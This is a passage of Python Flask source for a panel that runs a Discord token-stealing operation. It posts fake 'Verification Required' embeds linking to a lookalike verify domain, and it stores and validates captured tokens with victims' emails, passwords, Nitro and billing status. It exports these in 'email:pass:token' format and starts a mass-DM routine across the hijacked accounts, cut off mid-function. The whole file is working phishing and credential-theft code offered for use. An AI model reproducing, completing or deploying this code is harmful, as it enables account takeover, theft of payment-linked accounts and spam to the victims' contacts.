<button type="submit">Sign In</button></form></div></body></html>'''
    return make_response(page)

@app.route('/unknown_admin/panel')
@_admin_required
def admin_panel():
    import html as _h
    accs = _load_accounts()
    logs = _get_login_logs()

    # Gather per-identifier stats
    user_rows = ''
    for acc in accs:
        ident = str(acc['identifier'])
        tkns = _load_tokens(ident)
        valid = tkns.get('valid', [])
        invalid = tkns.get('invalid', [])
        nitro = sum(1 for t in valid if t.get('nitro'))
        billing = sum(1 for t in valid if t.get('has_billing'))
        last_ip = ''
        for l in logs:
            if l['identifier'] == ident:
                last_ip = l['ip']
                break
        user_rows += f'''<tr>
<td>{_h.escape(acc["username"])}</td><td>{_h.escape(ident)}</td>
<td style="color:#22c55e">{len(valid)}</td><td style="color:#ef4444">{len(invalid)}</td>
<td style="color:#818cf8">{nitro}</td><td style="color:#eab308">{billing}</td>
<td style="color:#94a3b8;font-family:monospace;font-size:12px">{_h.escape(last_ip)}</td>
<td><button class="exp-btn" onclick="exportTokens('{_h.escape(ident)}','{_h.escape(acc["username"])}')">Export</button>
<button class="del-btn" onclick="delAccount('{_h.escape(acc["username"])}')">Delete</button></td></tr>'''

    # Login log rows
    log_rows = ''
    for l in logs[:100]:
        log_rows += f'''<tr><td>{_h.escape(l["username"])}</td><td>{_h.escape(l["identifier"])}</td>
<td style="font-family:monospace;font-size:12px">{_h.escape(l["ip"])}</td>
<td style="color:#64748b;font-size:12px">{_h.escape(l["logged_at"][:19].replace("T"," "))}</td></tr>'''

    page = '''<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Admin Panel</title><style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,sans-serif;background:#0a0a14;color:#e2e8f0;min-height:100vh}
.top{background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;height:56px;display:flex;align-items:center;justify-content:space-between}
.top h1{font-size:18px;font-weight:700;color:#fff}
.top a{color:#ef4444;text-decoration:none;font-size:13px;font-weight:600}
.wrap{max-width:1100px;margin:0 auto;padding:24px}
.section{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;margin-bottom:20px}
.section h3{font-size:16px;font-weight:600;margin-bottom:16px;color:#fff}
table{width:100%;border-collapse:collapse}
th{text-align:left;font-size:11px;text-transform:uppercase;letter-spacing:0.05em;color:#64748b;padding:8px 12px;border-bottom:1px solid #1e293b}
td{padding:10px 12px;border-bottom:1px solid rgba(30,41,59,0.5);font-size:13px;color:#c7d2fe}
tr:hover{background:rgba(99,102,241,0.05)}
.add-form{display:flex;gap:10px;margin-bottom:16px;flex-wrap:wrap}
.add-form input{padding:8px 14px;background:#1a1a2e;border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:13px;outline:none}
.add-form input:focus{border-color:#6366f1}
.add-btn{padding:8px 20px;background:#22c55e;border:none;border-radius:8px;color:#fff;font-size:13px;font-weight:600;cursor:pointer}
.add-btn:hover{background:#16a34a}
.del-btn{padding:4px 12px;background:rgba(239,68,68,0.15);border:1px solid rgba(239,68,68,0.3);color:#ef4444;border-radius:6px;font-size:12px;cursor:pointer}
.del-btn:hover{background:rgba(239,68,68,0.3)}
.exp-btn{padding:4px 12px;background:rgba(34,197,94,0.15);border:1px solid rgba(34,197,94,0.3);color:#22c55e;border-radius:6px;font-size:12px;cursor:pointer;margin-right:6px}
.exp-btn:hover{background:rgba(34,197,94,0.3)}
.exp-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.7);display:none;align-items:center;justify-content:center;z-index:999}
.exp-box{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:32px;text-align:center;max-width:400px;width:90%}
.exp-box h3{margin-bottom:16px;color:#fff}
.exp-box button{padding:10px 24px;border:none;border-radius:8px;font-size:13px;font-weight:600;cursor:pointer;margin:6px}
.exp-box .btn-tok{background:#6366f1;color:#fff}.exp-box .btn-full{background:#22c55e;color:#fff}
.exp-box .btn-cancel{background:#1e293b;color:#94a3b8}
.msg{display:inline-block;margin-left:12px;color:#22c55e;font-size:13px;opacity:0;transition:opacity .3s}
.msg.show{opacity:1}
.stat-row{display:flex;gap:16px;margin-bottom:20px;flex-wrap:wrap}
.stat-c{background:#0d0d1a;border:1px solid #1e293b;border-radius:10px;padding:16px 20px;flex:1;min-width:140px}
.stat-c .sl{font-size:11px;text-transform:uppercase;color:#64748b;margin-bottom:2px}
.stat-c .sv{font-size:24px;font-weight:700}
</style></head><body>
<div class="top"><h1>Admin Panel</h1><a href="/unknown_admin/logout">Sign Out</a></div>
<div class="wrap">
<div class="stat-row">
<div class="stat-c"><div class="sl">Total Accounts</div><div class="sv" style="color:#6366f1">''' + str(len(accs)) + '''</div></div>
<div class="stat-c"><div class="sl">Total Valid</div><div class="sv" style="color:#22c55e" id="gs-valid">0</div></div>
<div class="stat-c"><div class="sl">Total Invalid</div><div class="sv" style="color:#ef4444" id="gs-invalid">0</div></div>
<div class="stat-c"><div class="sl">Total Nitro</div><div class="sv" style="color:#818cf8" id="gs-nitro">0</div></div>
</div>

<div class="section">
<h3>Manage Accounts</h3>
<div class="add-form">
<input id="new-user" placeholder="Username"><input id="new-pass" placeholder="Password" type="password"><input id="new-ident" placeholder="Identifier #">
<button class="add-btn" onclick="addAccount()">+ Add Account</button><span class="msg" id="add-msg">Added!</span>
</div>
<table><thead><tr><th>Username</th><th>ID</th><th>Valid</th><th>Invalid</th><th>Nitro</th><th>Billing</th><th>Last IP</th><th></th></tr></thead>
<tbody id="acc-tbody">''' + user_rows + '''</tbody></table>
</div>

<div class="section">
<h3>Login History</h3>
<table><thead><tr><th>Username</th><th>ID</th><th>IP</th><th>Time</th></tr></thead>
<tbody>''' + log_rows + '''</tbody></table>
</div>
</div>

<script>
// Compute global totals from table
(function(){
    var rows=document.querySelectorAll('#acc-tbody tr');
    var tv=0,ti=0,tn=0;
    rows.forEach(function(r){
        var cells=r.querySelectorAll('td');
        if(cells.length>=6){
            tv+=parseInt(cells[2].textContent)||0;
            ti+=parseInt(cells[3].textContent)||0;
            tn+=parseInt(cells[4].textContent)||0;
        }
    });
    document.getElementById('gs-valid').textContent=tv;
    document.getElementById('gs-invalid').textContent=ti;
    document.getElementById('gs-nitro').textContent=tn;
})();

function addAccount(){
    var u=document.getElementById('new-user').value.trim();
    var p=document.getElementById('new-pass').value.trim();
    var ident=document.getElementById('new-ident').value.trim();
    if(!u||!p||!ident){alert('Fill all fields');return}
    fetch('/unknown_admin/api/accounts',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({username:u,password:p,identifier:ident})
    }).then(function(r){return r.json()}).then(function(j){
        if(j.ok){ location.reload(); }
        else { alert(j.error||'Failed'); }
    });
}
function delAccount(u){
    if(!confirm('Delete account '+u+'?')) return;
    fetch('/unknown_admin/api/accounts',{method:'DELETE',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({username:u})
    }).then(function(r){return r.json()}).then(function(j){
        if(j.ok){ location.reload(); }
        else { alert(j.error||'Failed'); }
    });
}
var _expIdent='',_expUser='';
function exportTokens(ident,user){
    _expIdent=ident;_expUser=user;
    document.getElementById('exp-overlay').style.display='flex';
}
function closeExport(){document.getElementById('exp-overlay').style.display='none'}
function doExport(fmt){
    closeExport();
    fetch('/unknown_admin/api/export',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({identifier:_expIdent,format:fmt})
    }).then(function(r){return r.json()}).then(function(j){
        if(j.download){
            var blob=new Blob([j.download],{type:'text/plain'});
            var a=document.createElement('a');
            a.href=URL.createObjectURL(blob);
            a.download='tokens_'+_expUser+'_'+_expIdent+'.txt';
            a.click();
        } else { alert(j.error||'No tokens'); }
    });
}
</script>
<div class="exp-overlay" id="exp-overlay" onclick="if(event.target===this)closeExport()">
<div class="exp-box"><h3>Export Tokens</h3><p style="color:#94a3b8;font-size:14px;margin-bottom:16px">Choose export format</p>
<button class="btn-tok" onclick="doExport('token')">Tokens Only</button>
<button class="btn-full" onclick="doExport('full')">Email:Pass:Token</button><br>
<button class="btn-cancel" onclick="closeExport()">Cancel</button>
</div></div>
</body></html>'''
    return make_response(page)

@app.route('/unknown_admin/api/accounts', methods=['POST', 'DELETE'])
@_admin_required
def admin_api_accounts():
    if request.method == 'POST':
        data = request.get_json(force=True)
        username = str(data.get('username', '')).strip()
        password = str(data.get('password', '')).strip()
        identifier = str(data.get('identifier', '')).strip()
        if not username or not password or not identifier:
            return jsonify({'error': 'All fields required'}), 400
        accs = _load_accounts()
        for a in accs:
            if a['username'] == username:
                return jsonify({'error': 'Username already exists'}), 409
        accs.append({'username': username, 'password': password, 'identifier': identifier})
        _save_accounts(accs)
        return jsonify({'ok': True})
    elif request.method == 'DELETE':
        data = request.get_json(force=True)
        username = str(data.get('username', '')).strip()
        if not username:
            return jsonify({'error': 'Username required'}), 400
        accs = _load_accounts()
        before = len(accs)
        accs = [a for a in accs if a['username'] != username]
        if len(accs) == before:
            return jsonify({'error': 'Not found'}), 404
        _save_accounts(accs)
        return jsonify({'ok': True})

@app.route('/unknown_admin/api/export', methods=['POST'])
@_admin_required
def admin_api_export():
    data = request.get_json(force=True)
    identifier = str(data.get('identifier', '')).strip()
    fmt = data.get('format', 'token')
    if not identifier:
        return jsonify({'error': 'identifier required'}), 400
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    if not valid:
        return jsonify({'error': 'No valid tokens'})
    lines = []
    for t in valid:
        tok = t.get('token', '')
        if fmt == 'full':
            email = t.get('email', '') or ''
            pw = t.get('password', '') or ''
            lines.append(f'{email}:{pw}:{tok}')
        else:
            lines.append(tok)
    return jsonify({'ok': True, 'download': '\n'.join(lines)})

@app.route('/unknown_admin/logout')
def admin_logout():
    session.pop('_admin', None)
    return redirect('/unknown_admin')


@app.route('/login', methods=['GET', 'POST'])
def login():
    error = ''
    if request.method == 'POST':
        ip = request.headers.get('X-Forwarded-For', request.remote_addr or '').split(',')[0].strip()
        if not _check_login_rate(ip):
            error = '<div class="error">Too many login attempts. Try again later.</div>'
        else:
            username = request.form.get('username', '').strip()
            password = request.form.get('password', '')
            user = _get_user(username)
            stored_pw = user.get('password', '') if user else ''
            if user and hmac.compare_digest(stored_pw.encode(), password.encode()):
                session.permanent = True
                session['username'] = username
                session['identifier'] = str(user['identifier'])
                _record_login_ip(str(user['identifier']), username, ip)
                return redirect(f'/{user["identifier"]}')
        error = '<div class="error">Invalid username or password</div>'
    page = _LOGIN_PAGE.replace('{{ERROR}}', error)
    return make_response(page)


@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')


@app.route('/<identifier>')
@login_required
def dashboard(identifier):
    # User can only access their own identifier
    if session.get('identifier') != str(identifier):
        return make_response('Access denied.', 403)

    import html as _h
    cfg = _load_config(identifier)
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    invalid = tkns.get('invalid', [])
    billing_count = sum(1 for t in valid if t.get('has_billing'))
    nitro_count = sum(1 for t in valid if t.get('nitro'))

    # Embed token data as JSON for client-side rendering
    def _safe_token(t):
        return {k: v for k, v in t.items() if k not in ('backup_codes', 'totp_secret', 'id', 'identifier')}

    # Don't embed full tokens inline — page loads instantly, JS fetches async
    token_data_json = json.dumps({'valid': [], 'invalid': []})
    token_data_json = token_data_json.replace('</', '<\\/')

    # Load servers for this identifier
    servers = _load_servers(identifier)
    servers_safe = [{k: v for k, v in s.items() if k != 'bot_token'} for s in servers]
    servers_json = json.dumps(servers_safe)
    servers_json = servers_json.replace('</', '<\\/')

    page = _DASHBOARD_PAGE
    page = page.replace('{{IDENTIFIER}}', _h.escape(str(identifier)))
    page = page.replace('{{USERNAME}}', _h.escape(session.get('username', '?')))
    page = page.replace('{{VALID_COUNT}}', str(len(valid)))
    page = page.replace('{{INVALID_COUNT}}', str(len(invalid)))
    page = page.replace('{{NITRO_COUNT}}', str(nitro_count))
    page = page.replace('{{BILLING_COUNT}}', str(billing_count))
    page = page.replace('{{TOKEN_DATA_JSON}}', token_data_json)
    page = page.replace('{{SERVERS_JSON}}', servers_json)
    page = page.replace('{{DM_ENABLED_JSON}}', 'true' if cfg.get('dm_enabled') else 'false')
    page = page.replace('{{SERVER_COUNT}}', str(len(servers)))
    return make_response(page)


@app.route('/<identifier>/config', methods=['POST'])
@login_required
def save_config_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    cfg = _load_config(identifier)
    for key in ('webhook', 'dm_message'):
        if key in data:
            cfg[key] = str(data[key])
    if 'dm_enabled' in data:
        cfg['dm_enabled'] = bool(data['dm_enabled'])
    _save_config(identifier, cfg)
    return jsonify({'ok': True})


@app.route('/<identifier>/tokens_summary')
@login_required
def tokens_summary_route(identifier):
    """Lightweight endpoint: just counts + a version hash so JS knows when to refetch."""
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    invalid = tkns.get('invalid', [])
    # Build a quick fingerprint from count + newest tokens
    vcount = len(valid)
    icount = len(invalid)
    nitro = sum(1 for t in valid if t.get('nitro'))
    billing = sum(1 for t in valid if t.get('has_billing'))
    # Hash based on token list to detect changes
    sig = f"{vcount}:{icount}:{','.join(t.get('token','')[:8] for t in valid[-5:])}"
    import hashlib
    version = hashlib.md5(sig.encode()).hexdigest()[:12]
    return jsonify({'valid_count': vcount, 'invalid_count': icount,
                    'nitro': nitro, 'billing': billing, 'version': version})


@app.route('/<identifier>/tokens_json')
@login_required
def tokens_json_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    invalid = tkns.get('invalid', [])
    def _safe(t):
        return {k: v for k, v in t.items() if k not in ('backup_codes', 'totp_secret', 'id', 'identifier')}
    return jsonify({
        'valid': [_safe(t) for t in valid],
        'invalid': [_safe(t) for t in invalid],
    })


@app.route('/<identifier>/delete_token', methods=['POST'])
@login_required
def delete_token_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    d = request.get_json(silent=True) or {}
    token = d.get('token', '')
    if not token:
        return jsonify({'error': 'missing token'}), 400
    tkns = _load_tokens(identifier)
    before = len(tkns.get('valid', [])) + len(tkns.get('invalid', []))
    tkns['valid'] = [t for t in tkns.get('valid', []) if t.get('token') != token]
    tkns['invalid'] = [t for t in tkns.get('invalid', []) if t.get('token') != token]
    after = len(tkns['valid']) + len(tkns['invalid'])
    if after < before:
        _save_tokens(identifier, tkns)
    return jsonify({'ok': True})


@app.route('/<identifier>/send_embed', methods=['POST'])
@login_required
def send_embed_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    d = request.get_json(silent=True) or {}
    channel_id = d.get('channel_id', '').strip()
    server_int = d.get('server_int')
    title = d.get('title', 'Verification Required')
    desc = d.get('description', '')
    color_hex = d.get('color', '#5865F2').lstrip('#')
    if not channel_id or not channel_id.isdigit():
        return jsonify({'error': 'Invalid channel ID'})
    servers = _load_servers(identifier)
    srv = None
    for s in servers:
        if str(s.get('server_int')) == str(server_int):
            srv = s
            break
    if not srv or not srv.get('bot_token'):
        return jsonify({'error': 'Server not found or missing bot token'})
    guild_name = srv.get('guild_name', 'Server') or 'Server'
    guild_id = srv.get('guild_id', '')
    role_id = srv.get('verify_role_id', '')
    verify_url = f'https://restorecordverify.info/{guild_id}/{role_id}/{identifier}/{server_int}'
    # Replace {server_name} placeholder
    desc = desc.replace('{server_name}', guild_name)
    try:
        color_int = int(color_hex, 16)
    except ValueError:
        color_int = 0x5865F2
    payload = {
        'embeds': [{
            'title': title,
            'description': desc,
            'color': color_int
        }],
        'components': [{
            'type': 1,
            'components': [
                {'type': 2, 'style': 5, 'label': 'Verify', 'url': verify_url},
                {'type': 2, 'style': 5, 'label': 'Why?', 'url': 'https://discord.com/terms'}
            ]
        }]
    }
    import urllib.parse
    body = json.dumps(payload).encode('utf-8')
    req = urllib.request.Request(
        f'https://discord.com/api/v10/channels/{channel_id}/messages',
        data=body, method='POST',
        headers={
            'Authorization': f'Bot {srv["bot_token"]}',
            'Content-Type': 'application/json',
            'User-Agent': 'DiscordBot (https://discord.com, 1.0)'
        }
    )
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return jsonify({'ok': True})
    except urllib.error.HTTPError as e:
        err_body = ''
        try:
            err_body = e.read().decode('utf-8', errors='replace')
        except Exception:
            pass
        print(f'[embed] Discord error {e.code}: {err_body}')
        return jsonify({'error': f'Discord API error {e.code}: {err_body[:200]}'})
    except Exception as e:
        return jsonify({'error': str(e)})


@app.route('/<identifier>/findings')
@login_required
def findings_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    with _findings_lock:
        finds = list(_findings_store.get(identifier, []))
    return jsonify({'findings': finds})


@app.route('/<identifier>/servers')
@login_required
def list_servers_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    servers = _load_servers(identifier)
    safe = []
    for s in servers:
        sc = dict(s)
        sc.pop('bot_token', None)
        safe.append(sc)
    return jsonify({'servers': safe})


@app.route('/<identifier>/servers', methods=['POST'])
@login_required
def save_server_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    bot_token = data.get('bot_token', '').strip()
    guild_id = data.get('guild_id', '').strip()
    verify_role_id = data.get('verify_role_id', '').strip()
    server_int = data.get('server_int')
    srv_webhook = data.get('webhook', '').strip()
    srv_dm_message = data.get('dm_message', '').strip()
    srv_alias = data.get('alias', '').strip()

    existing = None
    if server_int is not None:
        server_int = int(server_int)
        for s in _load_servers(identifier):
            if int(s['server_int']) == server_int:
                existing = s
                break
        if not existing:
            return jsonify({'error': 'Server not found'}), 404
        if not bot_token:
            bot_token = existing.get('bot_token', '')
        if not guild_id:
            guild_id = existing.get('guild_id', '')
        # Preserve existing per-server fields if not provided
        if 'webhook' not in data:
            srv_webhook = existing.get('webhook', '')
        if 'dm_message' not in data:
            srv_dm_message = existing.get('dm_message', '')
        if 'alias' not in data:
            srv_alias = existing.get('alias', '')
    else:
        # New server — bot token is optional, guild_id required
        if not guild_id:
            return jsonify({'error': 'Guild ID is required'}), 400

    guild_name = (existing or {}).get('guild_name', '')
    guild_icon = (existing or {}).get('guild_icon', '')
    member_count = (existing or {}).get('member_count', 0)
    if bot_token and guild_id:
        try:
            r = _bot_api('GET', f'https://discord.com/api/v9/guilds/{guild_id}?with_counts=true',
                         headers={'Authorization': f'Bot {bot_token}',
                                  'User-Agent': 'DiscordBot (https://restorecordverify.info, 1.0)',
                                  'Content-Type': 'application/json'},
                         timeout=10)
            print(f'[servers] Bot token validate: guild={guild_id} status={r.status_code}')
            if r.status_code == 200:
                gdata = r.json()
                guild_name = gdata.get('name', '')
                member_count = gdata.get('approximate_member_count', 0)
                icon_hash = gdata.get('icon', '')
                if icon_hash:
                    guild_icon = f'https://cdn.discordapp.com/icons/{guild_id}/{icon_hash}.png?size=128'
            elif r.status_code == 401:
                return jsonify({'error': 'Invalid bot token (401)'}), 400
            elif r.status_code == 403:
                return jsonify({'error': 'Bot not in this guild (403)'}), 400
            else:
                try:
                    body = r.text[:200]
                except Exception:
                    body = ''
                return jsonify({'error': f'Discord error {r.status_code}: {body}'}), 400
        except Exception as e:
            print(f'[servers] Bot token validation exception: {e}')
            return jsonify({'error': f'Validation failed: {e}'}), 400

    if server_int is None:
        servers = _load_servers(identifier)
        server_int = max((int(s['server_int']) for s in servers), default=0) + 1

    server = {
        'server_int': server_int,
        'guild_id': guild_id,
        'verify_role_id': verify_role_id,
        'bot_token': bot_token,
        'guild_name': guild_name,
        'guild_icon': guild_icon,
        'member_count': member_count,
        'created_at': (existing or {}).get('created_at', datetime.now(timezone.utc).isoformat()),
        'webhook': srv_webhook,
        'dm_message': srv_dm_message,
        'alias': srv_alias,
    }
    _save_server(identifier, server)
    return jsonify({'ok': True, 'server_int': server_int, 'guild_name': guild_name, 'member_count': member_count, 'alias': srv_alias})


@app.route('/<identifier>/servers/<int:server_int>', methods=['DELETE'])
@login_required
def delete_server_route(identifier, server_int):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    _delete_server(identifier, server_int)
    return jsonify({'ok': True})


@app.route('/<identifier>/test_webhook', methods=['POST'])
@login_required
def test_webhook_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    server_int = data.get('server_int')
    webhook_url = ''
    if server_int is not None:
        for s in _load_servers(identifier):
            if str(s.get('server_int')) == str(server_int) and s.get('webhook'):
                webhook_url = s['webhook']
                break
    if not webhook_url:
        cfg = _load_config(identifier)
        webhook_url = cfg.get('webhook', '')
    if not webhook_url:
        return jsonify({'error': 'No webhook URL configured for this server'}), 400
    try:
        embed = {
            'title': 'Webhook Test',
            'description': f'This is a test from Token Panel (Server #{server_int})',
            'color': 0x6366f1,
            'footer': {'text': f'Identifier: {identifier}'},
            'timestamp': datetime.now(timezone.utc).isoformat(),
        }
        payload = json.dumps({'embeds': [embed]}).encode('utf-8')
        req = urllib.request.Request(webhook_url, data=payload, method='POST',
                                     headers={'Content-Type': 'application/json',
                                              'User-Agent': 'TokenPanel/1.0'})
        with urllib.request.urlopen(req, timeout=10) as resp:
            return jsonify({'ok': True})
    except Exception as e:
        return jsonify({'error': str(e)}), 400


@app.route('/<identifier>/action_logs')
@login_required
def action_logs_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    action = request.args.get('action', '')
    try:
        since = max(0, int(request.args.get('since', 0)))
    except (ValueError, TypeError):
        since = 0
    logs = _get_action_logs(identifier, action, since)
    stats = _get_action_stats(identifier, action)
    running = _is_action_running(identifier, action)
    return jsonify({'logs': logs, 'stats': stats, 'running': running})


@app.route('/<identifier>/action', methods=['POST'])
@login_required
def manager_action(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    action = data.get('action', '')
    tkns = _load_tokens(identifier)

    # Token limit from popup (0=all)
    try:
        token_limit = int(data.get('token_limit', 0))
    except (ValueError, TypeError):
        token_limit = 0

    # Specific token targeting (from per-token Manage panel)
    specific_token = data.get('specific_token', '').strip()

    def _limited(lst):
        if specific_token:
            return [t for t in lst if t.get('token') == specific_token][:1]
        return lst[:token_limit] if token_limit > 0 else lst

    if action == 'stop':
        target = data.get('target', '')
        if target:
            _request_stop(identifier, target)
            _log_action(identifier, target, '⏹ Stop requested', 'yellow')
            # For voice: actively close all WebSockets (like data_hub.py _on_stop)
            if target == 'join_voice':
                vkey = (str(identifier), 'join_voice')
                with _voice_ws_lock:
                    ws_map = _voice_ws_registry.pop(vkey, {})
                for tok_str, ws in ws_map.items():
                    try: ws.close()
                    except: pass
        return jsonify({'ok': True})

    elif action == 'export':
        lines = []
        for t in tkns.get('valid', []):
            u = t.get('username', '')
            e = t.get('email', '')
            tok = t.get('token', '')
            lines.append(f'{u}:{e}:{tok}' if u else tok)
        return jsonify({'ok': True, 'download': '\n'.join(lines), 'message': f'Exported {len(lines)} tokens'})

    elif action == 'recheck':
        if _is_action_running(identifier, 'recheck'):
            return jsonify({'error': 'Recheck already running'})
        valid = _limited(tkns.get('valid', []))
        total = len(valid)
        if not total:
            return jsonify({'error': 'No valid tokens to check'})

        _clear_action_logs(identifier, 'recheck')
        _clear_action_stats(identifier, 'recheck')
        _reset_stop_flag(identifier, 'recheck')
        _set_action_running(identifier, 'recheck', True)
        stop = _get_stop_flag(identifier, 'recheck')

        gen = _new_action_gen(identifier, 'recheck')
        def _recheck_worker():
            _log_action(identifier, 'recheck', f'Re-checking {total} tokens...', 'accent')
            still_valid = []
            now_invalid = []
            dead_tokens = set()

            def _check_one(t):
                if stop.is_set():
                    still_valid.append(t)
                    return
                tok = t.get('token', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]
                info = _fetch_token_info(tok, fast=True)
                if info is None:
                    now_invalid.append(t)
                    dead_tokens.add(tok)
                    _inc_action_stat(identifier, 'recheck', 'dead')
                    _log_action(identifier, 'recheck', f'  💀 {uname} — dead', 'red')
                elif info:
                    t.update(info)
                    still_valid.append(t)
                    _inc_action_stat(identifier, 'recheck', 'valid')
                    _log_action(identifier, 'recheck', f'  ✓ {uname}', 'green')
                else:
                    _inc_action_stat(identifier, 'recheck', 'errors')
                    _log_action(identifier, 'recheck', f'  ✗ {uname} — error (possible rate limit)', 'red')
                    still_valid.append(t)

            with ThreadPoolExecutor(max_workers=8) as pool:
                pool.map(_check_one, valid)

            # Reload fresh from DB and merge results to avoid overwriting concurrent changes
            fresh = _load_tokens(identifier)
            # Keep any tokens that weren't in this recheck batch
            checked_set = {t.get('token') for t in valid}
            untouched_valid = [t for t in fresh.get('valid', []) if t.get('token') not in checked_set]
            fresh['valid'] = untouched_valid + still_valid
            fresh['invalid'] = fresh.get('invalid', []) + now_invalid
            _save_tokens(identifier, fresh)
            stats = _get_action_stats(identifier, 'recheck')
            _log_action(identifier, 'recheck', f'═══ Done · {stats.get("valid",0)} valid, {stats.get("dead",0)} dead ═══', 'accent')
            _finish_action(identifier, 'recheck', gen)

        _action_pool.submit(_recheck_worker)
        return jsonify({'ok': True, 'message': f'Re-checking {total} tokens...'})

    elif action == 'import':
        raw_tokens = data.get('tokens', [])
        if not isinstance(raw_tokens, list):
            return jsonify({'error': 'invalid tokens'})
        existing = {t.get('token') for t in tkns.get('valid', [])}
        existing.update(t.get('token') for t in tkns.get('invalid', []))
        new_entries = []
        dupes = 0
        for raw in raw_tokens:
            raw = str(raw).strip()
            if not raw:
                continue
            # Support email:pass:token format
            email_parsed = ''
            pass_parsed = ''
            tok = raw
            parts = raw.split(':')
            if len(parts) >= 3:
                # Could be email:pass:token — token is usually the longest part
                candidate = parts[-1]
                if len(candidate) > 40:
                    tok = candidate
                    email_parsed = parts[0]
                    pass_parsed = ':'.join(parts[1:-1])
            if tok and tok not in existing:
                entry = {
                    'token': tok, 'user_id': '', 'username': '', 'display_name': '',
                    'email': email_parsed, 'phone': '', 'password': pass_parsed, 'ip': '', 'avatar_url': '',
                    'nitro': False, 'nitro_type': 0, 'mfa': False, 'has_billing': False,
                    'billing_type': '', 'guilds_count': 0, 'friend_count': 0, 'badges': 0,
                    'verified': False, 'captured_at': datetime.now(timezone.utc).isoformat(),
                }
                tkns['valid'].append(entry)
                new_entries.append(entry)
                existing.add(tok)
            else:
                dupes += 1
        _save_tokens(identifier, tkns)
        added = len(new_entries)

        _clear_action_logs(identifier, 'import')
        _clear_action_stats(identifier, 'import')
        _reset_stop_flag(identifier, 'import')
        _set_action_running(identifier, 'import', True)
        _set_action_stat(identifier, 'import', 'duplicate', dupes)
        stop = _get_stop_flag(identifier, 'import')

        if not added:
            _log_action(identifier, 'import', f'0 new tokens ({dupes} duplicates)', 'yellow')
            _set_action_running(identifier, 'import', False)
            return jsonify({'ok': True, 'message': f'0 new (all duplicates)'})

        _log_action(identifier, 'import', f'Imported {added} tokens, fetching info... ({dupes} dupes skipped)', 'accent')
        gen = _new_action_gen(identifier, 'import')

        def _fetch_imported():
            dead = []
            for i, entry in enumerate(new_entries):
                if stop.is_set():
                    _log_action(identifier, 'import', '⏹ Stopped', 'yellow')
                    break
                tok = entry['token']
                info = _fetch_token_info(tok)
                if info is None:
                    dead.append(entry)
                    _inc_action_stat(identifier, 'import', 'dead')
                    _log_action(identifier, 'import', f'  [{i+1}] 💀 dead', 'red')
                elif info:
                    entry.update(info)
                    _upsert_token(identifier, entry, is_valid=True)
                    _inc_action_stat(identifier, 'import', 'added')
                    uname = info.get('display_name') or info.get('username') or tok[:12]
                    _log_action(identifier, 'import', f'  [{i+1}] ✓ {uname}', 'green')
                else:
                    _inc_action_stat(identifier, 'import', 'added')
                    _log_action(identifier, 'import', f'  [{i+1}] ✓ (no info)', 'dim')

            if dead:
                tkns_fresh = _load_tokens(identifier)
                dead_set = {e['token'] for e in dead}
                moved = [t for t in tkns_fresh['valid'] if t['token'] in dead_set]
                tkns_fresh['valid'] = [t for t in tkns_fresh['valid'] if t['token'] not in dead_set]
                tkns_fresh['invalid'].extend(moved)
                _save_tokens(identifier, tkns_fresh)

            stats = _get_action_stats(identifier, 'import')
            _log_action(identifier, 'import', f'═══ Done · {stats.get("added",0)} added, {stats.get("dead",0)} dead ═══', 'accent')
            _finish_action(identifier, 'import', gen)

        _action_pool.submit(_fetch_imported)
        return jsonify({'ok': True, 'message': f'Imported {added} tokens'})

    elif action == 'mass_dm':
        message = data.get('message', '').strip()
        if not message:
            return jsonify({'error': 'Message required'})
        # ALL tokens — ignore _limited, use everything
        valid = tkns.get('valid', [])
        if specific_token:
            valid = [t for t in valid if t.get('token') == specific_token][:1]
        if not valid:
            return jsonify({'error': 'No valid tokens'})

        _clear_action_logs(identifier, 'mass_dm')
        _clear_action_stats(identifier, 'mass_dm')
        _reset_stop_flag(identifier, 'mass_dm')
        _set_action_running(identifier, 'mass_dm', True)
        stop = _get_stop_flag(identifier, 'mass_dm')
        gen = _new_action_gen(identifier, 'mass_dm')

        def _mass_dm_worker():
            _log_action(identifier, 'mass_dm', f'Mass DM · {len(valid)} tokens · all parallel', 'accent')

            # ── DEBUG PRE-SCAN: count open DMs + guild text channels across all tokens ──
            total_dms = 0
            total_guild_channels = 0
            scan_dead = 0
            _log_action(identifier, 'mass_dm', f'⏳ Pre-scan: counting DMs & guild channels across {len(valid)} tokens...', 'cyan')

            def _prescan_token(t):
                tok = t.get('token', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]
                if not tok:
                    return (0, 0, False)
                dm_count = 0
